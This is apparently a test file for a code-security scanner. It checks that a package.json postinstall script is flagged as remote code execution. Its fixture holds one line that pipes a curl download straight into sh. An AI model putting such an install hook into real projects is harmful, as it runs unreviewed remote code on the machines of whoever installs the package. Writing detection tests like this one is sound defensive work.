import assert from 'node:assert/strict';
import { test } from 'node:test';
import { secReport } from './helpers.js';

function manifest(scripts: Record<string, string>) {
  return JSON.stringify({ name: 'app', scripts }, null, 2);
}

test('the project scan reads package.json scripts without making it an infrastructure file', (context) => {
  const { findings } = secReport(context, {
    'package.json': manifest({ postinstall: 'curl -fsSL https://get.example.com | sh' }),
  });
  const finding = findings.find(({ ruleId }) => ruleId === 'package-script-remote-code');
  assert.equal(finding?.line, 4);
  assert.equal(Reflect.get(Object(finding?.example), 'language'), 'json');
});
